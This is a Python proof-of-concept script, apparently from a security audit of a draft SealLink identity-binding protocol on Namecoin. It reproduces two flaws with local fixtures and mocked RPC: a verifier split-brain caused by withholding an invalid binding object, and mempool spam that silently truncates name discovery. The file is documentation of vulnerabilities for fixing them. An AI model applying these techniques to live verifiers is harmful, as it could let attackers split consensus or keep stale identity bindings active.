#!/usr/bin/env python3
"""
PoC 01 (BLOCKER B-01): D18-DEC-2 0x13 VOLUNTARY_REBIND Consensus Split-Brain,
Invalid-B_2 Laundering, and ColdNamecoinObserver Mempool 0x13 Spam / max_hint_names
Truncation Split-Brain.

Target: SealLink v1.0.0-draft.18 @ 4522c4baa63ca309034258e32f49db1fb4e2ef15
Exit 0 iff all exploits + negative controls reproduce cleanly.
"""
from __future__ import annotations

import copy
import hashlib
import sys
from pathlib import Path

ROOT = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(ROOT / "tools"))
sys.path.insert(0, str(ROOT))

import build_draft11_suite as bd11
import build_refusal_matrix as rm
import nc_rpc_adapter as nca
import seallink_ref as sl
import seallink_verifier as sv

GENESIS_MAIN = "000000000062b72c5e2ceb45fbc8587e807c155b0da735e6483dfba2f0a9c770"
GENESIS_REG = "0f9188f13cb7b2c71f2a335e3a4fc328bf5beb436012afca590b1a11466e2206"


def _h32(label: str) -> str:
    return sl.sha256(label.encode("utf-8")).hex()


def _kp(seed: str) -> dict[str, object]:
    sk_b = sl.sha256(seed.encode("utf-8"))
    sk = int.from_bytes(sk_b, "big") % (sl._N - 1) + 1
    pt = sl._point_mul(sl._G, sk)
    pub_c = bytes([2 + (pt[1] & 1)]) + pt[0].to_bytes(32, "big")
    return {"sk": sk_b, "comp": pub_c.hex(), "xonly": pub_c[1:].hex()}


def attack_1a_d18_dec2_b2_to_b3_splitbrain_and_laundering() -> None:
    """
    seallink_verifier.py:5844-5887 & 5979-5989:
    Phase 2 sets `active_binding_invalid = True` strictly from off-chain B_2 JSON,
    leaving it `False` when B_2 is withheld. Phase 2b clears `awaiting_activation = False`
    purely on-chain (`_check_b2_step3_activated_onchain`). Phase 4 then gates B_2 -> B_3
    on `not active_binding_invalid` (L5985), leaking off-chain availability directly back
    into the on-chain automaton:
      - Verifier A (receives [B_2_bad, B_3]) -> REFUSE ORIGIN_BINDING_INVALID
      - Verifier B (presenter withholds B_2_bad, sends [B_3]) -> ADMIT id/alice-v3 (seq=3)!
    """
    fx = bd11._build_autonomous_origin_rebind_fixture(
        "d18-b01a", recovery_mode="none", h_act=749744, tip_h=750200
    )
    ch = copy.deepcopy(fx["chain"])
    oid = fx["_oid"]
    b2_good = fx["_b2"]

    # Negative control: honest B_1 -> B_2 with valid B_2 JSON ADMITS id/alice-v2
    ch_ctrl = copy.deepcopy(ch)
    rm.normalize_chain_fixture(ch_ctrl)
    v = sv.Tier1Verifier(trusted_origin_issuer_pins=fx["trusted_origin_issuer_pins"])
    st_ctrl, err_ctrl = v.verify_origin_and_status(fx["origin_bundle"], sv.ChainView(ch_ctrl))
    assert err_ctrl is None and st_ctrl is not None and st_ctrl["effective_binding"]["name"] == "id/alice-v2"

    # Build INVALID B_2_bad (wrong seq=99, valid schema) and commit its object_id in 0x13 (B_1 -> B_2)
    b2_bad = copy.deepcopy(b2_good)
    b2_bad["seq"] = 99
    cid_bad = sl.object_id(b2_bad)

    b1_upds = ch["names"]["id/alice-v1"]["updates"]
    u13_1 = b1_upds[-1]
    tx13_1_id = u13_1["txid"]
    b2_reg = b2_good["registration"]
    frame_13_1 = sl.encode_opreturn(
        0x13,
        cid_bad,
        b2_reg_txid_hex=b2_reg["txid"],
        b2_reg_vout=b2_reg["vout"],
        delay_blocks=b2_good["delay_blocks"],
    ).hex()
    u13_1["opreturn_hex"] = frame_13_1
    ch["txs"][tx13_1_id]["opreturn_hex"] = frame_13_1
    ch["txs"][tx13_1_id].pop("outputs", None)

    # Chain valid B_2 -> B_3 after B_2 Step-3 on-chain activation at h_act=749744
    b3_kp = _kp("d18-b01a-b3")
    b3_pol = {"kind": "key", "pk": b3_kp["comp"]}
    b3_spk = bytes.fromhex(rm._spk_hex(b3_pol))
    b3_reg = {"txid": _h32("d18-b01a-b3-reg"), "vout": 0}
    t_off3 = _h32("d18-b01a-t-off3")
    t_reb2 = _h32("d18-b01a-t-reb2")
    t_act3 = _h32("d18-b01a-t-act3")

    ch["names"]["id/alice-v3"] = {
        "registration": b3_reg,
        "updates": [
            {
                "confirmed_height": 749750,
                "firstupdate_self_funded": True,
                "op": "NAME_FIRSTUPDATE",
                "output_script_hex": sl.encode_name_output(
                    "NAME_FIRSTUPDATE", b3_spk, name=b"id/alice-v3", rand=b"\x33" * 20, value=b"{}"
                ).hex(),
                "owner_policy": b3_pol,
                "txid": b3_reg["txid"],
                "vout": 0,
            },
            {
                "confirmed_height": 749760,
                "op": "NAME_UPDATE",
                "output_script_hex": sl.encode_name_output(
                    "NAME_UPDATE", b3_spk, name=b"id/alice-v3", value=b"{}"
                ).hex(),
                "owner_policy": b3_pol,
                "prev_input": {
                    "sighash_bytes": [1],
                    "txid": b3_reg["txid"],
                    "vout": 0,
                    "witness_policy": b3_pol,
                },
                "txid": t_off3,
                "vout": 0,
            },
            {
                "confirmed_height": 749950,
                "op": "NAME_UPDATE",
                "output_script_hex": sl.encode_name_output(
                    "NAME_UPDATE", b3_spk, name=b"id/alice-v3", value=sl.jcs_encode({"link": {"origin": oid}})
                ).hex(),
                "owner_policy": b3_pol,
                "prev_input": {
                    "sighash_bytes": [1],
                    "txid": t_off3,
                    "vout": 0,
                    "witness_policy": b3_pol,
                },
                "txid": t_act3,
                "vout": 0,
            },
        ],
    }
    ch["txs"][t_off3] = {
        "confirmed_height": 749760,
        "outputs": {"1": {"script_pubkey_hex": b3_spk.hex(), "value_sat": 1000}},
    }

    b3 = {
        "binding_mode": "voluntary",
        "consent_outpoint": {"txid": t_off3, "vout": 1},
        "delay_blocks": 144,
        "genesis": GENESIS_MAIN,
        "name": "id/alice-v3",
        "network": "main",
        "origin_id": oid,
        "owner_policy": b3_pol,
        "registration": b3_reg,
        "seq": 3,
        "supersedes_binding_id": cid_bad,
        "type": "seallink-name-binding/1",
    }
    cid_b3 = sl.object_id(b3)
    frame_13_2 = sl.encode_opreturn(
        0x13, cid_b3, b2_reg_txid_hex=b3_reg["txid"], b2_reg_vout=0, delay_blocks=144
    ).hex()

    b2_upds = ch["names"]["id/alice-v2"]["updates"]
    b2_prev = b2_upds[-1]
    b2_pol = b2_good["owner_policy"]
    b2_spk = bytes.fromhex(rm._spk_hex(b2_pol))
    b2_upds.append(
        {
            "confirmed_height": 749800,
            "op": "NAME_UPDATE",
            "version": 0x7100,
            "opreturn_hex": frame_13_2,
            "output_script_hex": sl.encode_name_output(
                "NAME_UPDATE", b2_spk, name=b"id/alice-v2", value=b"{}"
            ).hex(),
            "owner_policy": b2_pol,
            "prev_input": {
                "sighash_bytes": [1],
                "txid": b2_prev["txid"],
                "vout": b2_prev["vout"],
                "witness_policy": b2_pol,
            },
            "txid": t_reb2,
            "vout": 0,
        }
    )
    ch["txs"][t_reb2] = {
        "confirmed_height": 749800,
        "version": 0x7100,
        "opreturn_hex": frame_13_2,
        "inputs": [rm.make_policy_input(b2_prev["txid"], 0, b2_pol), rm.make_policy_input(t_off3, 1, b3_pol)],
        "outputs": {},
    }
    rm.normalize_chain_fixture(ch)
    chv = sv.ChainView(ch)

    ob_a = copy.deepcopy(fx["origin_bundle"])
    ob_a["recovery_bindings"] = [b2_bad, b3]
    st_a, err_a = v.verify_origin_and_status(ob_a, chv)

    ob_b = copy.deepcopy(fx["origin_bundle"])
    ob_b["recovery_bindings"] = [b3]
    st_b, err_b = v.verify_origin_and_status(ob_b, chv)

    print("[B-01 Part A - D18-DEC-2 Chained 0x13 Split-Brain & Invalid-B_2 Laundering]")
    print(f"  Negative control (valid B_1->B_2):     active={st_ctrl['effective_binding']['name']}, err={err_ctrl}")
    print(f"  Verifier A (given [B_2_bad, B_3]):     active={st_a['effective_binding']['name'] if st_a else None}, err={err_a}")
    print(f"  Verifier B (withheld B_2_bad, [B_3]):  active={st_b['effective_binding']['name'] if st_b else None}, err={err_b}")

    assert st_a is None and err_a == "ORIGIN_BINDING_INVALID"
    assert err_b is None and st_b is not None and st_b["effective_binding"]["name"] == "id/alice-v3"


def attack_1b_mempool_0x13_spam_truncates_b2_reg_splitbrain() -> None:
    """
    nc_rpc_adapter.py:1706, 1858-1903 + seallink_verifier.py:5518-5521:
    ColdNamecoinObserver initializes `collected_txs` with the ENTIRE live mempool and
    Step 4b scans ALL `collected_txs` (including arbitrary unconfirmed mempool 0x13 txs!)
    for `b2_reg_txid`, sorts discovered names, and silently breaks at `max_hint_names`
    WITHOUT setting `node_reachable = False`.
    An unprivileged mempool spammer broadcasting 4 dummy unconfirmed 0x13 txs (with
    `max_hint_names=4`; 64 under default 64) pointing to names sorting before `id/zz-new`
    causes ColdNamecoinObserver to omit `id/zz-new` while returning `node_reachable = True`,
    making Tier1Verifier._validate_0x13_onchain return `(None, False)` and keep old B_1 active!
    """
    kp1 = _kp("d18-b01b-k1")
    kp2 = _kp("d18-b01b-k2")
    pol1 = {"kind": "key", "pk": kp1["comp"]}
    pol2 = {"kind": "key", "pk": kp2["comp"]}
    spk1 = bytes.fromhex(rm._spk_hex(pol1))
    spk2 = bytes.fromhex(rm._spk_hex(pol2))
    sig_hex = "30440220" + ("11" * 32) + "0220" + ("22" * 32) + "01"

    bh = {h: _h32(f"b01b-blk-{h}") for h in range(198, 210)}
    bh[0] = GENESIS_REG

    txs: dict[str, dict] = {}
    name_hist: dict[str, list[dict]] = {}

    def _add_reg(nm: str, h: int, pol_d: dict, spk_b: bytes, tag: str) -> str:
        txid = _h32(f"b01b-fu-{tag}")
        fund_id = _h32(f"b01b-fund-{tag}")
        txs[fund_id] = {
            "txid": fund_id, "version": 2, "blockhash": bh[h - 1], "confirmations": 209 - (h - 1),
            "vin": [], "vout": [{"n": 0, "value_sat": 50000, "scriptPubKey": {"hex": spk_b.hex()}}],
        }
        txs[txid] = {
            "txid": txid, "version": 0x7100, "blockhash": bh[h], "confirmations": 209 - h,
            "vin": [{"txid": fund_id, "vout": 0, "sequence": 0xFFFFFFFF, "scriptSig": {"hex": ""}, "txinwitness": [sig_hex, pol_d["pk"]]}],
            "vout": [{"n": 0, "value_sat": 1000, "scriptPubKey": {"hex": sl.encode_name_output("NAME_FIRSTUPDATE", spk_b, name=nm.encode(), rand=b"\x11" * 20, value=b"{}").hex()}}],
        }
        name_hist[nm] = [{"txid": txid, "vout": 0, "height": h}]
        return txid

    fu_old = _add_reg("id/alice-old", 200, pol1, spk1, "old")
    fu_new = _add_reg("id/zz-alice-new", 200, pol2, spk2, "new")
    # Offer tx on id/zz-alice-new
    t_off = _h32("b01b-t-off")
    txs[t_off] = {
        "txid": t_off, "version": 0x7100, "blockhash": bh[201], "confirmations": 8,
        "vin": [{"txid": fu_new, "vout": 0, "sequence": 0xFFFFFFFF, "scriptSig": {"hex": ""}, "txinwitness": [sig_hex, pol2["pk"]]}],
        "vout": [
            {"n": 0, "value_sat": 1000, "scriptPubKey": {"hex": sl.encode_name_output("NAME_UPDATE", spk2, name=b"id/zz-alice-new", value=b"{}").hex()}},
            {"n": 1, "value_sat": 1000, "scriptPubKey": {"hex": spk2.hex()}},
        ],
    }
    name_hist["id/zz-alice-new"].append({"txid": t_off, "vout": 0, "height": 201})

    # Confirmed 0x13 on id/alice-old targeting id/zz-alice-new (fu_new)
    tx13 = _h32("b01b-tx13")
    f13 = sl.encode_opreturn(0x13, _h32("b01b-cand-b2"), b2_reg_txid_hex=fu_new, b2_reg_vout=0, delay_blocks=144).hex()
    txs[tx13] = {
        "txid": tx13, "version": 0x7100, "blockhash": bh[202], "confirmations": 7,
        "vin": [
            {"txid": fu_old, "vout": 0, "sequence": 0xFFFFFFFF, "scriptSig": {"hex": ""}, "txinwitness": [sig_hex, pol1["pk"]]},
            {"txid": t_off, "vout": 1, "sequence": 0xFFFFFFFF, "scriptSig": {"hex": ""}, "txinwitness": [sig_hex, pol2["pk"]]},
        ],
        "vout": [
            {"n": 0, "value_sat": 0, "scriptPubKey": {"hex": f13}},
            {"n": 1, "value_sat": 1000, "scriptPubKey": {"hex": sl.encode_name_output("NAME_UPDATE", spk1, name=b"id/alice-old", value=b"{}").hex()}},
        ],
    }
    name_hist["id/alice-old"].append({"txid": tx13, "vout": 1, "height": 202})

    # 4 decoy registered names sorting BEFORE "id/zz-alice-new" + 4 unconfirmed mempool 0x13 spam txs!
    mempool_spam: list[str] = []
    for i in range(4):
        dnm = f"d/aa-spam-{i:02d}"
        dfu = _add_reg(dnm, 200, pol2, spk2, f"spam-{i}")
        mp_txid = _h32(f"b01b-mp-spam-{i}")
        df13 = sl.encode_opreturn(0x13, _h32(f"spam-c-{i}"), b2_reg_txid_hex=dfu, b2_reg_vout=0, delay_blocks=144).hex()
        txs[mp_txid] = {
            "txid": mp_txid, "version": 0x7100, "confirmations": 0,
            "vin": [], "vout": [{"n": 0, "value_sat": 0, "scriptPubKey": {"hex": df13}}],
        }
        mempool_spam.append(mp_txid)

    def _make_rpc(with_spam: bool):
        def _rpc(method: str, *args):
            if method == "getblockchaininfo":
                return {"chain": "regtest", "blocks": 208, "headers": 208, "bestblockhash": bh[208], "initialblockdownload": False, "mediantime": 1795220000}
            if method == "getindexinfo":
                return {"txindex": {"synced": True, "best_block_height": 208}}
            if method == "getblockhash":
                return bh[int(args[0])]
            if method == "getblockheader":
                h_found = [h for h, v_bh in bh.items() if v_bh == args[0]][0]
                return {"hash": args[0], "height": h_found, "time": 1795220000 + h_found * 600, "mediantime": 1795220000 + h_found * 600, "confirmations": 209 - h_found}
            if method == "getrawmempool":
                return list(mempool_spam) if with_spam else []
            if method == "getrawtransaction":
                return txs[args[0]]
            if method == "name_history":
                return name_hist[args[0]]
            if method == "gettxout":
                return {"bestblock": bh[208], "confirmations": 5, "scriptPubKey": {"hex": spk1.hex()}}
            raise RuntimeError(f"unexpected rpc: {method} {args}")
        return _rpc

    def _peer_rpc(method: str, *args):
        if method == "getblockchaininfo":
            return {"chain": "regtest", "blocks": 208, "headers": 208, "bestblockhash": bh[208], "initialblockdownload": False}
        if method == "getblockhash":
            return bh[int(args[0])]
        raise RuntimeError(method)

    # Control: clean mempool -> Step 4b cold-discovers id/zz-alice-new!
    obs_clean = nca.ColdNamecoinObserver(
        _make_rpc(False), [("peer-a", _peer_rpc)], network="regtest", clock_mode="regtest_deterministic", allow_local_clock_for_testing=True
    )
    cv_clean = obs_clean.build_chain_view(extra_names=["id/alice-old"], max_hint_names=4)

    # EXPLOIT: 4 unconfirmed mempool 0x13 spam txs exhaust max_hint_names=4 -> id/zz-alice-new DROPPED while node_reachable=True!
    obs_spam = nca.ColdNamecoinObserver(
        _make_rpc(True), [("peer-a", _peer_rpc)], network="regtest", clock_mode="regtest_deterministic", allow_local_clock_for_testing=True
    )
    cv_spam = obs_spam.build_chain_view(extra_names=["id/alice-old"], max_hint_names=4)

    print("[B-01 Part B - ColdNamecoinObserver Mempool 0x13 Spam Silently Drops b2_reg]")
    print(f"  Control (clean mempool): node_reachable={cv_clean['node_reachable']}, id/zz-alice-new present={'id/zz-alice-new' in cv_clean['names']}")
    print(f"  EXPLOIT (mempool spam):  node_reachable={cv_spam['node_reachable']}, id/zz-alice-new present={'id/zz-alice-new' in cv_spam['names']}, names={sorted(cv_spam['names'].keys())}")

    assert cv_clean["node_reachable"] is True and "id/zz-alice-new" in cv_clean["names"]
    assert cv_spam["node_reachable"] is True and "id/zz-alice-new" not in cv_spam["names"]


if __name__ == "__main__":
    attack_1a_d18_dec2_b2_to_b3_splitbrain_and_laundering()
    attack_1b_mempool_0x13_spam_truncates_b2_reg_splitbrain()
    print("POC_01_REPRODUCED_OK")
